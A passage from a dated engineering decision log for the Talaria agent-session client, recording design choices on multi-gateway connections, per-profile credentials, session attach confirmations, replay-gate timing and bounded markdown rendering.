**Revisit when.** A probe needs to surface structured error data rather than a sentence — the
redactor is written for prose and a structured payload would want the recorder's key-based rule
instead.

## 2026-08-17

### The `/sessions` rows are registry summaries, and the listing-only row helpers are gone

**Author.** v0.4 fleet-turn plan, unit U4 (R3, PC2).

**Decision.** The session picker reads the registry, not a reply. Opening `/sessions` folds both
sweeps — `session.list` for identity, `session.active_list` for liveness — into `FleetState` under
one shared poll epoch, and the rows are built from the registry by `flatten_registry_sessions`. Each
row leads with the fixed facts (lifecycle, what the session is waiting on, the source and age of the
last observation) and puts the gateway-supplied title last, clipped. The v0.2 row helpers that
formatted a `session.list` row directly — `SessionRow`, `flatten_sessions`, `format_session_label`,
`format_session_detail` — are deleted rather than kept beside the new ones.

**Rationale.** `session.list` carries no lifecycle field at all (re-confirmed live in
`docs/analysis/2026-08-17-v0-4-topology-verification.md`), so a listing-only row can say when a
session started and never what it is doing — which is the whole question an operator opens the
picker to answer. Keeping both row builders would leave one of them unreachable, and an unreachable
formatter is the kind of code that gets edited by somebody who believes it renders. The absolute
start timestamp goes with them: the registry's ages ride the frame clock, so they reproduce exactly
under replay, which an absolute wall-clock stamp never did.

**Rejected alternative.** *Keep the listing-only source as the degraded path for a gateway with no
roster.* It is not needed: a listing-seeded row that no poll has confirmed already renders as
never-observed, which is the honest degraded row, and a failed roster call leaves the epochs
disagreeing so nothing is retired on the strength of a sweep that never happened.

**Revisit when.** A second connection's rows share the picker — the flattener is already
per-profile, but the ordering and the title would then need to say which gateway a row belongs to.

### An attach latches what it could not recover, except when it recovered something

**Author.** v0.4 fleet-turn plan, unit U4 (KTD8, KTD2's amended resolution rule).

**Decision.** After a confirmed attach, `pending_approval` and `pending_clarify` in the reply become
ordinary request events and register as ordinary cards. Anything else the row was waiting on latches
a visible resolved-failed — on the registry row and in the transcript, one sentence in both places.
The single exception is a wait whose *kind was never named*: when the row only ever reported the
gateway's flattened `waiting`, the latch is withheld if the reply hydrated anything at all, and
stands if it hydrated nothing.

**Rationale.** A prompt announced to the transport an attach displaced is unrecoverable by
construction — no method re-announces it, and inventing a card would be a claim — so silence would
leave a control the operator can never answer. But a polled row cannot say *which* kind it was
waiting on (U1 verified the row carries no kind), so "a prompt was lost" printed on a row while two
recovered cards sit on the screen is a contradiction the operator has no way to resolve.

**What bounds it, stated honestly.** The first draft of this entry said "the next roster poll says
so again". That overstates what U4 ships: the only caller of `session.active_list` in this unit is
the `/sessions` picker, so until U6 wires the poll loop, "the next roster poll" means "the next time
the operator opens the picker". And there is a case with no signal at all: a session holding both a
hydratable approval and a non-hydratable sudo or secret hydrates the approval, the latch is withheld,
the orphaned prompt then times out gateway-side without emitting anything (the removal-without-
emission hazard at `talaria/domain/state.py:959`), and the next roster reports the session idle. The
operator is never told anything was lost.

That is a real cost, accepted rather than hidden, because the alternative — printing "a prompt was
lost" beside two recovered cards — is a contradiction on every attach rather than a silence on a
narrow one. The honest fix is the revisit condition below, not a different guess.

**Rejected alternative.** *Latch whenever the row was waiting, kind or no kind.* It is more
conservative in the abstract and worse in practice, for the contradiction above — and this run
already latches on every attach against the revision serving this machine, which hydrates nothing.

**Revisit when.** The gateway exposes the pending kind on a roster row, or a query surface for
non-approval pending prompts exists. Either one turns the flattened case into a named one and the
exception disappears.

### `session.active_list` is baselined evidence-only, and never version-gated

**Author.** v0.4 fleet-turn plan, unit U4 (a correction to KTD4).

**Decision.** The roster method gets a `MethodBaseline` entry classified `evidence-only`: pinned,
named in the compatibility report as unverified at runtime, and not called at startup. U4 calls it
on demand when the picker opens, exactly as `session.create` and `session.resume` are called on
demand. No version check gates it.

**Rationale.** The compatibility-coverage test requires every gateway method Talaria names to be
pinned, and it is right to. Read-only classification would add a startup probe, which is unit U5's
work and a different question. The no-version-gate half is a correction of record: the plan's KTD4
names `session.active_list` as a method the old pin does not have, and U1's enumeration found it
registered at the old pin, at the checkout, and on the wire this machine serves — only
`approval.pending` is genuinely new. A gate built on the plan's sentence would refuse a roster from
gateways that have always had one.

**Revisit when.** U5 adds the seam probes. The classification moves to `read-only` there, with the
probe cadence and the named-absence rendering that unit owns.

### Selecting a profile *ensures* a connection; retargeting one socket is now the fallback

**Author.** v0.4 fleet-turn plan, unit U2 (KTD1).

**Decision.** `ConnectionSet.ensure(profile)` is what `/profiles <n>` means when a connection set is
present: the chosen profile's gateway is brought up **beside** the connections already open and
becomes the home for the next `session.create`/`session.resume`, and no other connection is touched.
`LiveSource.switch_to_endpoint` — which retargets one socket, and therefore drops whatever it was
connected to — stays as the lower-level primitive for a Talaria holding exactly one connection, and
`TalariaApp` picks between them structurally (`self.connections is None`).

**Rationale.** The gateway routes session events to the one client transport that owns the session
and broadcasts nothing else — verified on the wire in
`docs/analysis/2026-08-17-v0-4-topology-verification.md`, where a connection displaced by an activate
received exactly zero further session-scoped frames at all four ownership flips of the run. So a
connection is the *sole* feed for its gateway's sessions, and dropping it to look at another gateway
loses precisely the sessions the operator switched in order to watch. The failure notices differ for
the same reason the acts do: a failed ensure says "that profile is not connected, everything else is
unchanged", while a failed switch has to say where the operator has been left instead.

**Rejected alternative.** *Keep drop-switching and let the registry re-seed on the way back* — the
rows would be re-fetched but the events that arrived while the connection was down are gone, and a
roster that silently loses the interval it was not watching is the `never-observed`-versus-`idle`
confusion this release exists to remove.

**Revisit when.** A single connection can carry another gateway's sessions — that is, if Hermes ever
routes cross-process session events to a client that asks for them.

### A named profile's credential never falls back, and one name is the documented exception

**Author.** v0.4 fleet-turn plan, unit U2 (KTD5).

**Decision.** The credential file's top-level `token` stays the default profile's entry forever;
`[profiles.<name>]` tables add one `token` key each. A provider built for a named profile resolves
from its own table or raises, naming `talaria refresh-credential --profile <name>` — no top-level
fallback, no other profile's table, and no interactive prompt. The single exception is the profile
literally named `default`, whose provider reads its own table and then the top-level `token`,
because the top-level pair *is* that profile's entry under another spelling. A per-profile entry
carrying a `url` is refused: endpoints live in `[profiles.endpoints]` in `config.toml` and nowhere
else. Two configured profiles whose endpoints parse equal share one connection only when their
resolved tokens are byte-identical (compared with `hmac.compare_digest`); different tokens refuse the
launch and name both profiles.

**Rationale.** Each profile's Hermes dashboard mints its own session token and holds it in memory
only. A fallback would therefore present gateway A's credential to gateway B, and the refusal that
came back would read as an authentication problem against a gateway the operator never
misconfigured — sending them to rotate a token that was never for that gateway. The same reasoning
already produced `credential_unavailable` as a state distinct from `auth_failed` (v0.1 U4); this
extends it from one connection to N. The `url` refusal removes a precedence nobody defined before
anyone can depend on it.

**Rejected alternatives.** *Let a named profile fall back to the top-level token* — silently correct
on a one-gateway machine and silently wrong on every other, which is the worst available split.
*Allow a per-entry `url`* — a second place an address can come from, with an undefined precedence
against config, and the wrong resolution of it dials one gateway with another's credential.
*Refuse only the conflicting profile rather than the launch* — whichever credential were then picked
would still be presented to a gateway that did not mint it.

**Cost.** Pairing a second profile is an operator act: one `talaria refresh-credential --profile
<name>` per profile, against that profile's own dashboard.

**Revisit when.** Hermes issues a credential that is valid across a machine's profiles, which would
make the whole comparison moot.

### The frame log's version follows the connection count, and nothing else

**Author.** v0.4 fleet-turn plan, unit U2 (KTD6).

**Decision.** A recording with one connection is version 1 with no `profile` key and no
`connections` header — byte-identical to v0.1–v0.3. A recording with two or more is version 2:
every frame carries the `profile` it crossed, the header lists the connections, and `endpoint`
survives as a superset field naming the first. All connections write to one file in native arrival
order; there is no per-connection log and no merge rule.

**Rationale.** This format's own rule is that the version bumps when a reader must notice a change.
Session ids are unique within a gateway *process*, not across gateways, so a version-1-only reader
that skipped an unknown `profile` key would merge equal ids from two gateways into one session that
never existed — and do it silently. The bump makes that reader stop instead of misread. Keeping
single-connection runs at version 1 is what leaves `tests/recorder/test_equivalence.py` — the corpus
that pins the Python recorder equivalent to the TypeScript reference, and with it the redaction
guarantee — untouched by any of this.

**Rejected alternatives.** *One log per connection plus a run manifest* — invents a cross-log merge
rule exactly where determinism is the requirement. *Keep version 1 for multi-connection logs* — the
first draft's choice, reversed on the misread hazard above.

**Revisit when.** A reader needs a field whose absence changes meaning again; the additive-and-
tolerated case still does not warrant a bump, which is why the tolerance is stated in the contract.

## 2026-08-16

### Answering a blocked agent is driving, not authoring — the ideation's Q1 is ruled

**Author.** Operator ruling, 2026-08-16, at v0.4 requirements scoping.

**Decision.** Answering a blocked agent's approval, clarification, sudo, secret, or terminal-read
prompt counts as *driving* the agent — the same category of act as steering a session or typing a
message — not as *authoring* it. This settles open boundary question Q1 of
`docs/ideation/2026-08-02-talaria-product-shape-ideation.md`, which that document assumed but never
ruled. Constraint 7 — Talaria reads agent state and does not author agent identity — stands
unchanged; this ruling interprets it rather than amends it.

**Rationale.** Shipped precedent. Talaria has answered all four human-facing blocking prompts for
the focused session since the v0.2 answerability spine, and machine-answers terminal-read through
its bridge. That already *is* answering a blocked agent. A cross-session needs-you queue changes
where the answer is aimed from, not what is answered — and ruling the queue "authoring" while the
focused card ships would make the distinction turn on which pane the keystroke lands in, which is
no distinction at all.

**Rejected.** The authoring reading. It collapses ideation survivor 1 (the typed queue for
everything that needs a person) and takes four other survivors with it, while leaving the
already-shipped focused-card answer path unexplained.

**Revisit when.** A queue row's "answer" would write agent identity or configuration rather than
resolve a blocking prompt — profile edits, config writes, or any respond method whose effect
outlives the blocked question. Those stay outside Talaria under constraint 7 regardless of this
ruling.

### v0.4 topology: one concurrent connection per configured profile endpoint, sized now

**Author.** Operator ruling (multi-profile now) plus evidence pass, 2026-08-16, at v0.4 planning.

**Decision.** Talaria v0.4 dials every configured profile endpoint concurrently — the inventory is
`[profiles.endpoints]` plus the credential-file gateway as the default entry — with per-connection
credentials, epochs, reconnect, probes, and frame logs. The requirements' PC1 scope valve
(registry-over-the-configured-gateway only) is not taken.

**Rationale.** The running gateway's own source (revision `7095e23eb`) shows session events are
delivered only to the transport that owns the session (`tui_gateway/server.py:1637`), and sessions
in other profile-gateway processes are invisible to any single connection regardless. A 90-second
passive listen on a bare authenticated connection confirmed the silence empirically. The fleet
Talaria exists to watch can therefore only be reached by dialing each profile's gateway.

**Rejected.** One app-global connection using the gateway's remote-mode `profile` parameter (real
at the running revision, but it cannot observe sessions other clients drive, and other profiles'
processes stay out of reach entirely). Also rejected: the staged single-gateway valve — operator
ruling, same date.

**Revisit when.** Hermes ships a cross-process or broadcast event surface, or a listing that names
a session's profile.

### Attach is steal: activating another client's session requires a naming confirmation

**Author.** Operator ruling on gateway-source evidence, 2026-08-16, at v0.4 planning.

**Decision.** `session.activate` (and resume) rebinds the session's transport to the caller — the
displaced client is silently blinded (`tui_gateway/methods_session.py:1024`, `:110`). Talaria
therefore treats every live session it did not itself open, resume, or activate as another
client's, and interposes an explicit confirmation naming the detachment consequence before
activating it. Never silent. The confirmation scopes to **live** sessions (present in
`session.active_list`): resuming a historical session steals nothing live and gets no dialog —
always-confirming would train the operator to click through the one dialog that matters.

**Rationale.** The gateway sends the displaced client nothing (`session.reclaimed` fires only for
backend reaps), so a silent steal breaks the operator's other surface invisibly — the exact
fabricated-normalcy failure the fleet turn exists to eliminate, pointed at ourselves.

**Rejected.** Silent platform-semantics stealing (how Hermes's own frontends switch — but those
switch their *own* sessions); refusing foreign focus outright (turns queue items into dead ends,
violating the resolvability rule R17).

**Revisit when.** The gateway exposes transport identity on listings (making detached-orphan
distinguishable from attached-client), or notifies the displaced client.

### The queue answers approvals inline and only approvals; aiming stays head-of-queue

**Author.** Operator ruling, 2026-08-16, at v0.4 planning.

**Decision.** The needs-you queue's drill-down answers approval requests inline, through the same
single answer-path function the prompt cards use. Every other kind — clarify, secret, sudo, and
any kind the gateway grows later — navigates to its original session. Aiming stays head-of-queue
per requirement R18; the running gateway's new optional `request_id` on `approval.respond` is
recorded and deliberately unsent.

**Rationale.** `approval.respond` aims by session id from any connection, so a foreign approval is
answerable with no attach and no steal — the one kind where inline answering removes a hazard
instead of adding surface. The other kinds carry masking, hints, and focus semantics that live on
the card, and their pending state is not even queryable for sessions other clients drive.
Head-of-queue unsent-`request_id` behavior is correct on both the pinned and running revisions.

**Rejected.** Navigate-everything (forces the steal confirmation onto the one kind that does not
need it); inline-everything-answerable (per-kind wiring and secret-masking surface in a release
that already carries the topology work).

**Revisit when.** The probed baseline floor guarantees `request_id` semantics on every gateway
Talaria runs against — then per-request aiming can replace head-of-queue.

**Amended 2026-08-17** (operator ruling on the four-engine doc-review panel's blocking finding):
the unsent-always choice is reversed. The answer now carries the head approval's `request_id`
whenever one was observed, because the gateway removes queue heads on timeout and interrupt with
no event — the exact hazard the domain's uncorrelated-approval refusal documents — and the
running revision synthesizes ids that aim exactly. Head-of-queue *presentation* stands; the
refusal and deny-all fallback stand for the uncorrelated case; R18 was amended the same day.

### The protocol baseline re-pins to the running revision, with probed absence

**Author.** v0.4 planning, 2026-08-16.

**Decision.** v0.4's pinned read moves from `7f4d15515` (2026-08-01) to the running install's
`7095e23eb`: the release builds on `session.active_list` and `approval.pending`, which the old pin
does not have. Both are probed capabilities — a gateway lacking them gets fleet features off by
name while the single-session core keeps the old-pin baseline. U1 of the plan formalizes the new
read; RR-28's drift (an optional `request_id` on `approval.respond`) is recorded there.

**Rationale.** Building fleet features on methods the pin lacks while claiming the old pin would
make the baseline a fiction. Probing keeps the claim honest in both directions: old gateways
degrade to named absence, and the re-pin is a recorded diff rather than silent drift.

**Rejected.** A `session.list`-polling degraded roster for old gateways — the listing has no
lifecycle field, so that mode would fabricate exactly the zeroes requirement R10 forbids.

**Revisit when.** The next release needs a capability absent at `7095e23eb` — same procedure, new
entry.

## 2026-08-12

### The replay gate's catch-up grace is counted in re-renders, not in seconds

**Author.** v0.3 orchestration, 2026-08-12

**Decision.** The replay gate's mid-stream reachability check no longer ages its progress fingerprint
against the wall clock. It ages it against `app.render_ticks` — the coalescing flushes that actually
re-rendered the interface — with a wall-clock ceiling retained for one purpose only: catching a pane
that has stopped rendering altogether, which a re-render counter by construction cannot see.

**The defect it repairs.** `content_loss_failures` is the counter four of the gate's pass criteria
read (`talaria/replay/gate.py:1677`, `:1684`, `:1702`, `:1752`). One of the five sites feeding it, the
mid-stream reachability check, required the pane's last-applied snapshot to cover a fingerprint taken
`CATCHUP_GRACE_SECONDS` ago. Under that condition a pane that is merely behind because the machine is
busy is indistinguishable from a pane that lost content. It fired three times on CI, the third on a
pull request whose entire diff was two files under `docs/`.

**Why re-renders and not frames.** The first candidate aged the fingerprint in applied frames, and
that is wrong for a reason worth keeping: the pane's catch-up is governed by a time-based coalescing
timer, so at replay speed a frame-indexed grace expires inside a single flush interval and fails a
correct pane by a different route. The stress corpus replays roughly 460 frames per second against a
50-millisecond flush, about 23 frames per interval.

Re-renders are neither unit. `_render_tick` returns early when nothing is dirty and otherwise projects
current state, and ingestion sets the dirty flag — so one completed re-render after a fingerprint is
taken already guarantees the pane's snapshot covers it. Twenty is a wide margin over a structural
guarantee rather than a bet on a clock.

**Rejected: widening the wall-clock grace.** It moves the false-failure threshold without removing it,
and slows every gate run by the amount it widens. A grace wide enough to survive a loaded runner is
wide enough to miss a pane that is genuinely a second behind. The margin had already been widened once
for this exact failure; the test carries the scar in its own comment.

**Rejected: deleting the check.** The invariant is real — the pane may lag the live stream by design,
but it must have consumed everything the domain held a full grace ago. Deleting it trades a false
positive for a blind spot, on the one criterion that exists to catch content loss.

**Evidence, two proofs kept separate because this release has already conflated them once.** Teeth:
with `TranscriptPane.apply` mutated to stop recording what it applied, the check reports eight
failures and the assertion goes red. Stability: at 96 load processes on 24 cores, the repaired gate
passed 30 of 30 and the pre-repair gate failed 3 of 35, every failure `assert 1 == 0` on
`content_loss_failures` — the same assertion as all three CI occurrences, reproduced off a CI runner
for the first time.

**Revisit when** the pane's flush stops being time-based, or when a gate criterion needs to
distinguish a pane that is behind from a pane that has stopped. The wall-clock ceiling is the only
remaining time-dependent branch, and it is what would need re-thinking first.

### The function-key row is reduced to replay pacing, every other action gains a non-function-key primary (A4, KTD1-KTD5)

**Author.** unit A4, 2026-08-12, per docs/plans/2026-08-12-v0-3-unit-a4-function-key-row.md

**Decision.** The ten-binding row is re-decided as a whole rather than patched key by key:

- **F1 `jump_to_prompt` removed, not relocated.** The focus-owning card (A1) is the anchor; a card that owns focus leaves nothing to jump to (D9). On macOS F1 is eaten before Talaria sees it (hands-on notes:757), so the program cannot detect that it was eaten and cannot warn. The two residual cases where no card takes focus — a second card arriving while the first is outstanding, and a card arriving while the composer is non-empty — remain reachable via Tab and click; the help footer documents F1 as eaten and the card's own tint announces which control holds the caret. `PromptRegion.focus_first_unanswered` stays as the helper for deliberate focus moves, but no binding reaches it.
- **F2 `toggle_agents` and F4 `interrupt` leave the row as primaries.** Primary becomes `ctrl+g` plus a click on the status region for agents (`/agents` slash alias added), and `ctrl+c` for interrupt (F4 remains as alias). Both chords avoid bare `up-arrow` and bare `/` that spines C1/C2 claim for the composer.
- **F5 `follow_bottom` remains as alias; primary is `end` plus a bottom-edge click on the transcript pane.** Pressing `end` and clicking the transcript when not following call the same `follow_bottom` path so the "already following" notice cannot drift.
- **F3 `toggle_palette`, F6 `toggle_picker` (`/models`), F7 `toggle_profiles` (`/profiles`) remain as secondary aliases; their primaries are `/`, `/models`, `/profiles` already in the slash surface.** No new slash names are invented for them.
- **F8 `toggle_pause`, F9 `slow_down`, F10 `speed_up` stay primary on the row** (measured on 2026-08-10, F10 assumed alive by analogy with its neighbours and documented as such) and gain slash aliases `/pause`, `/resume`, `/speed` already in the command set.

**Discoverability.** The palette lists every local command with its function-key alias in the description (e.g., `/pause (F8)`), and the shell's help footer — a new one-row `HelpBar` — lists bindings scoped to the current mode so replay does not advertise live keys and live does not advertise pacing keys. The listing is static, not a runtime detector: a eaten key sends no bytes, so any in-process detector would invent a cause it cannot observe.

**Geometry.** Adding the footer costs one chrome row. `PromptRegion`'s `max-height` moves from 70% to 75% to keep two deny-all cards' hints visible at 80x24, and the viewport-row expectation in `tests/transport/test_bridges.py` moves from 18 to 17 (80x24) and 28 to 27 (80x34) for the same reason — the help bar is the cause, and the comment carries that provenance.

**Rejected:** patching eaten keys one by one (re-runs discovery every release), relocating the whole row to chords/leader (D9 reserves chords for no-anchor actions), removing the row entirely (replay pacing has no click target and pauses are single-key moments).

**Revisit when** a different desktop claims a different key, or `F10` is measured and found eaten — its disposition flips from primary to alias with no other change, because the alias already exists. If the two residual no-focus cases prove disorienting in the operator drive, the answer is a notice on the card path, not a new jump binding.

## 2026-08-11

### The fleet axis is deliberately deferred out of v0.3

**Author.** the operator, recorded in the
[v0.3 orchestration charter](../plans/2026-08-11-v0-3-orchestration-charter.md) and the
[v0.3 decision log](../plans/2026-08-11-v0-3-decision-log.md).

**Decision.** Survivors 1 through 17 and 20 through 28 of the
[Talaria product-shape ideation](../ideation/2026-08-02-talaria-product-shape-ideation.md) — the
typed queue across profiles, the telemetry exporter read, the append-only event ledger, the
session registry as root object, spawn-as-sessions, the Kanban engine of record, the
pane-manager integration, the headless core, the one-line status emitted elsewhere, and the
remaining fleet-axis items — are deferred out of v0.3 by explicit decision, not by neglect.
They are the substance of the ideation's Phase 2 and Later phases; nothing in v0.3's spines A,
B, or C advances them, and the release's scope is the single-session craft.

**Revisit when.** v0.3 ships and Talaria is in routine daily use against a live Hermes install
with more than one active profile — the point at which cross-session observability moves from a
design exercise to a live need. This is the precondition the ideation document's own phasing
sets: the MVP ("proves the seam and is useful on day one") must hold before Phase 2 ("the
harness starts to exist") reopens, and a single-session surface nobody uses daily does not
satisfy it.

### The ideation's boundary question Q1 has been answered in practice by shipping v0.2; Q2 remains open

**Author.** the operator, on the evidence of what shipped rather than on a design argument.

**Decision.** The [product-shape ideation](../ideation/2026-08-02-talaria-product-shape-ideation.md)
posed two open boundary questions. Q1 — "Does answering a blocked agent's question count as
driving the agent, or as authoring it?" — was assumed as *driving* throughout the ideation
document, with the note that a ruling of *authoring* would collapse survivor 1 and four others
with it. Shipping the v0.2 answerability spine answered it in practice: the approval card, the
jump-key mechanism, the escape-to-decline path, and the interrupt-and-sweep all treat answering
a blocked agent as driving — the operator steers the session, and the session's own agent
authored the work. That answer is now recorded rather than assumed.

Q2 — "May Talaria ship Hermes-side plugin code?" — **remains genuinely open.** Neither v0.2 nor
v0.3's stated scope answers it, and survivor 25 and cut R10 of the ideation document both
require it. It is recorded as open rather than implied settled.

## 2026-08-09

### Block-level markdown rendering is bounded by a two-tier descendant count, not a single line-widget cap, and ADR-0005 decisions 3 and 7 are amended accordingly

**Author.** Unit U1 of the
[v0.2 block-markdown plan](../plans/2026-08-09-talaria-v0-2-block-markdown-plan.md) (KTD1, KTD8;
R13), recorded in
[ADR-0006](../../platform-specs/04-architecture/adrs/0006-block-rendering-is-bounded-by-work-and-height.md)
before any widget work lands on it.

**Decision.** The bounded-rendering claim for the transcript pane is restated as four measurable
ceilings, each with an exact measurement point, rather than the single "500 line widgets at every
instant" cap ADR-0005 decision 3 recorded for v0.1:

- **Mounted descendant count, two tiers.** All mounted widgets count as descendants — a table's
  per-cell widgets included, since Textual's `Markdown` widget mounts one widget per cell and a
  probed three-line, 601-column table mounts 1,204 descendants from what would count as one
  top-level block. Tier one, the folded window (everything except the newest entry and the two
  live streaming tails), stays at or under 600 descendants — the gate's existing ceiling
  (`gate.py:69`), now counted as descendants instead of assumed to be one widget per line. Tier
  two, the newest entry and each live tail, falls back to non-wrapping line rendering when its
  descendant count (or a construct-aware estimate: top-level tokens plus table cells plus
  calibrated per-construct container overhead) exceeds 1,200, **or** its estimated wrapped rows —
  measured in Textual's display-cell width, never `len()` — exceed `mount_cap` (500). A probed
  100,000-character single line (one descendant, 1,353 rendered rows) and a probed 10,000-line
  open fence (one block, two descendants, 10,004 rows) are the reason both conditions exist:
  neither a descendant count nor a source-line count alone sees either shape.
- **The fallback renders non-wrapping** — one widget per projected line, wrap off, clipped at the
  viewport, with a banner naming the clip and its cause; the full line stays in the terminal-read
  buffer regardless of what the screen clips. Wrapping was probed and rejected twice (a single
  wrapping widget paints 1,283 rows; pre-split hard-wrapped fragments become ~1,283 widgets of
  their own, break the pane's `rendered_lines` reconstruction, and re-wrap on every resize).
  **Banner rows are charged to the fold arithmetic, never to a fixed headroom**: a fallen-back
  entry's accounted span is projected lines + 1, counted against the same 500-row `mount_cap` that
  bounds line content, because a fixed margin against a per-entry, unbounded-count cost is itself
  unbounded — 302 one-line fallen-back entries would put 602 widgets under a lines-only fold rule
  that never trips, while the accounted-row charge folds the same shape at 500 accounted rows.
  Banner rows count toward the cap and the fold arithmetic but stay out of the
  `condensed_count + lines-accounted-for == total` content identity — they are chrome, not
  content. The **banner-preserving odd-cut rule** disambiguates a fold target landing inside a
  fallen-back entry's accounted span: the cut folds content rows only — a partially retained
  entry keeps exactly one banner row (painted rows = retained projected lines + 1) — and a cut
  that would retain zero content rows rounds forward, folding the whole entry, banner included;
  a banner never stands alone in either direction.
- **Rendered height** is bounded by the same two tiers (the wrapped-rows condition covers the
  tall-but-few-descendants shapes a count alone misses); **reconcile work** is measured as
  parser-input bytes per coalescing boundary — the actual `Markdown.append` reparse window, which
  a probe shows grows with an unfinished block (499/999/1,499/1,999/2,499 bytes on five constant
  500-byte appends into an open fence), not the bytes handed to `append`; **latency** is p99
  per-boundary apply time under 50 ms across three adversarial workloads (a growing open fence, a
  growing table, a single ever-growing line), clocked with `time.monotonic()` around
  `TranscriptPane.apply`, first 10 boundaries excluded as warm-up.
- **Enforcement point.** `Markdown.update` mounts in batches of 200 off the message pump, holding
  old and new blocks transiently, so "at every instant" is not enforceable against the widget's
  own mechanics — ceilings are enforced at the 50 ms coalescing boundary Talaria controls, before
  each apply.

**Amends ADR-0005.** Decision 3 ("the transcript mounts at most 500 line widgets plus one
condensed block, at every instant") is superseded by the two-tier model above: 500 remains
`DEFAULT_MOUNT_CAP` — now the line cap for line-rendered surfaces and the wrapped-rows trigger
threshold — while 600 is the folded-window **descendant** ceiling. Decision 7 (untrusted text
reaches the screen only through `literal_text`) is amended, not broken: untrusted text may
additionally reach the screen through the KTD4-configured parser (`html=False`, `linkify=False`,
a pinned exact rule set) and its rendering hooks (links styled but with no click action metadata,
so `Markdown.LinkClicked` never fires; images render as `alt (target)` text, nothing fetched) —
and nothing else. Defang still runs before parse on both channels.

**Requirements amendments.** RA1: underscore emphasis and strikethrough enter scope (a real
parser can't disable one without disabling asterisk emphasis too; strikethrough is a GFM staple in
the same position) — both join the R9 allowlist, pinned by a snapshot test of the parser's exact
enabled rule set. RA2: R3's table-reachability requirement is met by cell wrapping, not cell
focus, using an explicit largest-remainder column-allocation rule (per-column cap
`max(8, floor(A/N))`, minimum `min(longest_word, CAP)`, ties to the leftmost column) because plain
wrapping doesn't survive Textual's `grid-columns: auto` layout — a live five-column probe at 80
columns assigned widths `[0, 0, 58, 1, 1]`. RA3: on fallen-back entries only, R11's
projection-to-screen visibility and R3's legibility narrow to one painted row per projected line
plus a banner naming the clip and cause — the gate proves the banner and the exact row count, not
clipped-cell reachability; a keyboard expand/inspect affordance is queued follow-up, not built now.
RA4 (operator-approved 2026-08-09, on the first full-scale gate run's evidence): KTD1(d)'s
latency quantile excludes the at-most-one flagged demotion boundary per workload — with ~90
post-warmup samples nearest-rank p99 is the maximum, and the one-time block-to-lines
representation switch mounts a capped widget run in a single `apply()` (~250 ms) that no
steady-state work can bring under 50 ms; the report records `demotion_boundary` and
`demotion_apply_ms` verbatim, so the cost is enforced nowhere but reported everywhere. The
rejected alternative was amortizing the demotion mount across coalescing intervals — claim-pure
but it grows catch-up machinery inside the reconcile path and the mid-stream banner
row-accounting, the two most heavily proven surfaces in the pane.
RA5 (operator-decided 2026-08-09, on the third full-scale run): the ceiling is enforced over the
steady-state phase only — a still-open block-rendered table re-renders wholesale per append
(the reparse window of an open construct is the whole construct), crossing 50 ms at ~340 rows
and plateauing at 54–59 ms until the 500-row demotion, after which every append measured ≤ 44 ms.
The block phase's peak is recorded verbatim (`block_phase_peak_ms`), never enforced. Rejected for
now, both queued: early demotion of open tables (~300 rows — touches the trigger, the two-sided
ownership proof, and the commit handoff's re-promotion) and incremental row-append inside the RA2
bounded-table wrapper.
The CR1 re-review qualification (2026-08-09): the newest-block condensation exemption yields to a
monster live tail — when the tail's retention consumes the whole budget, every senior unit folds,
the exempt block included, because prefix condensation admits no mid-buffer hole; and the tail's
folded rows live in their own provisional counter (`_tail_top`) beside the monotone committed
prefix (`_top`), composed by `condensed_count`, so a regenerated tail's vanished rows unfold
instead of permanently inflating the prefix.

**KTD8 fallback trigger and branch hold.** A separate, whole-feature fallback — reverting to the
existing styled-line-run renderer (`talaria/ui/markdown.py`) instead of the block-document widget
family — is invoked only on a red restated replay gate (U6) with measured evidence attached, and
taking it is itself a recorded amendment to R4, never a silent swap. No fallback code is written
ahead of that evidence. Units U4–U6 land on one feature branch that merges to `main` only after
U6's gate runs green and its cross-review (CR6) passes, so a red gate leaves `main` untouched and
the fallback decision — amend R4, or keep iterating on the branch — is an explicit operator gate
with numbers attached. Units U1–U3 merge independently of that branch.

**Rejected alternatives.** A single-tier descendant ceiling with no per-entry fallback (can't
distinguish "the folded window is too big" from "the entry currently streaming is too big," which
need different remedies). A top-level-block or source-line count as the mounting metric (three
separate probed counter-examples — the 601-column table, the mega-line, the 10,000-line fence —
none of which a single metric covers). A wrapping or pre-split-fragment fallback (both probed and
rejected; see the row counts above). Charging banner rows to a fixed headroom instead of the fold
arithmetic (unbounded against a per-entry cost). Reverting to the styled-line-run renderer ahead of
any gate evidence (spends the fallback on a guess instead of a measurement).

**Revisit when.** U6's replay gate runs against this claim — a green run moves ADR-0006 from
`proposed` to `accepted`; a red run is the KTD8 decision point. Textual is upgraded past 8.2.8,
since the per-cell mounting cost and `Markdown.update`/`append`/`get_stream` semantics this
decision depends on are version-specific and pinned by tests. The RA3 expand/inspect affordance is
taken up as an explicit scope decision, not a side effect of these numbers changing.

### Resumed history is decoded by a typed decoder and appended as committed entries, never replayed as synthesized events

**Decision.** `session.resume`'s `messages` array is turned into transcript entries by
`talaria/domain/history.py:decode_history` and appended through
`talaria/domain/state.py:seed_history`, a pure transition. No `GatewayEvent` is fabricated and
nothing goes through `apply_frame`.

**Rationale.** The event reducers carry turn, prompt and segment bookkeeping that history has
already been through: replaying a resumed conversation as events would advance `turn_index` once
per resumed turn, run the final-tail dedupe against segments from a different process, and put an
approval card on screen for a question the gateway stopped waiting on hours ago. The projection
serves committed content from `state.transcript` alone
(`talaria/domain/projection.py:transcript_view`), so appending entries is sufficient for the seeded
conversation to reach the screen.

The decoder is typed rather than a `role`-to-kind cast because the array is not uniform. Four row
shapes reach the wire from `tui_gateway/server.py:_history_to_messages`: text rows
(`role`/`text`/`row_id`), tool rows (`role`/`name`/`context`, carrying **no** `text` key at all),
assistant rows kept for their reasoning with empty visible text, and rows typed by `display_kind`
whose role is deliberately wrong — a model switch is persisted as a *user* row because strict
providers reject a late system message. A cast renders three of the four incorrectly, and two of
them as blank lines.

**Rejected alternatives.** Putting the element shapes in `MethodBaseline`
(`talaria/domain/compat.py:379`) — that structure is top-level by design and these shapes are nested
one level down; they live in a decoder contract test instead, with each fixture labelled `recorded`
or `source-transcribed` so a shape read from the gateway's source cannot masquerade as one a gateway
actually sent. Dropping elements the decoder does not understand — a malformed element and an
unknown role both take the `unknown-event` posture with their literal text preserved, because a
history the client cannot fully interpret must still show the operator that something was there.

**Revisit when.** The gateway adds a row shape whose content is structured rather than textual (the
`inflight` field is the near candidate, deliberately out of scope here), or when pagination of long
histories arrives and `messages_omitted` stops being a single boolean.

### Landing clears the transcript only when moving between two sessions, never on the first landing of a process

**Decision.** `talaria/domain/state.py:land_session` starts a fresh transcript buffer when the
focused session id changes from one session to a different one. It clears nothing when the id is
unchanged (the reconnect reading) and nothing when there was no focused session at all (the first
